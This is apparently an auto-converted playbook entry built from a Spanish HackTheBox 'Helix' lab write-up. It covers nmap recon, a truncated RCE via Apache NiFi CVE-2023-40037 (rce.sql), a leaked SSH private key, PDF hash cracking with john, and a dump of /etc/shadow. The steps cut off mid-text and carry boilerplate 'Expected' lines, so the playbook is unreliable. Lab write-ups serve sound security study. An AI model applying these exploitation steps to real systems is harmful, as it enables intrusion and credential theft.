---
id: challenge-hackthebox-helix-sckull-blog-781444
name: HackTheBox - Helix - sckull - Blog
description: > Source: https://sckull.github.io/posts/helix/ # HackTheBox - Helix [sckull](https://sckull.github.io/about/) · August 8, 2026 · 4 min read ·
category: web
triggers: [hackthebox - helix - sckull - blog, web, hackthebox, helix, sckull, blog]
tools: [curl]
artifacts: [.pdf]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-01b4a2d9b5de
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HackTheBox - Helix - sckull - Blog

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-01b4a2d9b5de.json` (`TECH-AF488F24F2D4C690`)
**Source validation:** `imported`

## When to use

- HackTheBox - Helix - sckull - Blog
- web

## Steps

### 1. Informacion de la Maquina

En Helix se realizo una enumeracion de subdominios para descubrir Nifi. A traves de esta ultima logramos la ejecucion de comandos y acceso inicial. Se encontro una clave privada para SSH que permitio el acceso a un nuevo usuario. Se interactuo con un servidor ‘OPC UA’ y, basados en la documentacion, se modificaron valores para cambiar el estado del sistema que junto a un script con ejecucion sudo permitio escalar privilegios. [Helix](https://app.hackthebox.com/machines/894) DificultadMEDIO OSLinux Fecha de Salida2026-05-09 Maker[0xDext3r](https://app.hackthebox.com/users/2074300) First User Blood[xiaowenji](https://app.hackthebox.com/users/2062260) (0H 15M 53S) First Root Blood[shkz](https:/

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Recon

### nmap `nmap` muestra multiples puertos abiertos: http (80) y ssh (22). bash 1# Nmap 7.99 scan initiated Sat May 16 00:48:03 2026 as: /usr/lib/nmap/nmap --privileged -p22,80 -sV -sC -oN nmap_scan 10.129.245.123 2Nmap scan report for 10.129.245.123 3Host is up (0.27s latency). 4 5PORT STATE SERVICE VERSION 622/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0) 7| ssh-hostkey: 8| 256 60:b3:f7:6c:0b:92:ab:00:ac:e7:12:e1:d1:26:9c:1e (ECDSA) 9|_ 256 c8:30:e6:cb:c6:cd:fc:0c:39:e5:34:04:20:07:b9:b3 (ED25519) 1080/tcp open http nginx 1.18.0 (Ubuntu) 11|_http-title: Did not follow redirect to http://helix.htb/ 12|_http-server-header: nginx/1.18.0 (Ubuntu) 13Service Info: OS:

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. User - Nifi

### CVE-2023-40037 Encontramos una vulnerabilidad para nifi que indica que no existe una validacion para las conexiones JDBC y JNDI, esto permitiria ejecutar codigo java arbitrario y resultaria en un RCE. [CVE-2023-40037](https://github.com/mbadanoiu/CVE-2023-40037/blob/main/Apache%20NiFi%20-%20CVE-2023-40037.pdf) muestra la explotacion a atraves del componente **ExecuteSQL** , donde se define `RUNSCRIPT FROM` a una URL con un archivo externo a ejecutar. Esta ultima define la ejecucion de comandos. Para la explotacion se creo el archivo `rce.sql` para la ejecucion de `ping`. bash 1❯ cat rce.sql 2CREATE ALIAS EXECVE AS $$ String execve(String cmd) throws java.io.IOException { java.util.Scanne

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. User - Operator

Dentro de los archivos de nifi encontramos un backup de la clave privada SSH para el usuario operator. bash 1nifi@helix:/opt/nifi-1.21.0/support-bundles$ ls -lah 2total 12K 3drwxr-x--- 2 nifi nifi 4.0K May 5 10:18 . 4drwxrwxr-x 16 nifi nifi 4.0K May 16 08:54 .. 5-rw-r----- 1 nifi nifi 411 Jan 25 13:15 operator_id_ed25519.bak 6nifi@helix:/opt/nifi-1.21.0/support-bundles$ cat operator* 7-----BEGIN OPENSSH PRIVATE KEY----- 8b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW 9QyNTUxOQAAACDouEevtXQL5puMEPQzMGEo/LSrbETsWVDH8B41VHNbOwAAAJhCUmdYQlJn 10WAAAAAtzc2gtZWQyNTUxOQAAACDouEevtXQL5puMEPQzMGEo/LSrbETsWVDH8B41VHNbOw 11AAAEBWd4qZPQ48ePEdHec/Fquwu8Apm+TkeJJTwODupeRtwui4R6+1dAv

**Expected:** Section objective confirmed; continue to the next documented step.

### 5. Privesc

### Helix Reactor Encontramos un archivo PDF protegido. Utilizamos `pdf2john` y `john` para obtener la contrasena. bash 1❯ pdf2john Operator\ Control\ \&\ Safety\ Guide.pdf 2Operator Control & Safety Guide.pdf:$pdf$5*6*256*-4*1*16*<REDACTED_HASH>*48*a3bf8039a5f2a39d85b611b374b74debe6be3aa6f01dc1a6e8dd5cd4157499f9a3efe04ca0c999bcac23d7efd22e8366*48*c8909cc91d0fa3d97bf1ce139c46df1936b2b9dc15a305a659d5eb2b1c3172da04ddf8efbfea0a98b3e5043e883ab3e7*32*d3e8e21436f4263214102eebcf3a51d2a4e5049fc2e2aaf50e594ce952db7011*32*a3b05cab12d5403fb8e96415a023560c9453cea981ddbb72d92650c0933785b5 3❯ pdf2john Operator\ Control\ \&\ Safety\ Guide.pdf > pdf_hash 4❯ john pdf_hash --wordlist=$ROCK 5Using default inpu

**Expected:** Section objective confirmed; continue to the next documented step.

### 6. Loot

### Dump Hashes Realizamos la lectura del archivo `/etc/shadow`. bash 1root@helix:~# cat /etc/shadow 2root:$y$j9T$qbccQVxYsOHj3tbGz7nGx0$IVeDHapbP0ssZP7djM0IGBJch7s9.n08SZPzHWChva6:20563:0:99999:7::: 3daemon:*:19977:0:99999:7::: 4bin:*:19977:0:99999:7::: 5sys:*:19977:0:99999:7::: 6sync:*:19977:0:99999:7::: 7games:*:19977:0:99999:7::: 8man:*:19977:0:99999:7::: 9lp:*:19977:0:99999:7::: 10mail:*:19977:0:99999:7::: 11news:*:19977:0:99999:7::: 12uucp:*:19977:0:99999:7::: 13proxy:*:19977:0:99999:7::: 14www-data:*:19977:0:99999:7::: 15backup:*:19977:0:99999:7::: 16list:*:19977:0:99999:7::: 17irc:*:19977:0:99999:7::: 18gnats:*:19977:0:99999:7::: 19nobody:*:19977:0:99999:7::: 20_apt:*:19977:0:99999:7

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
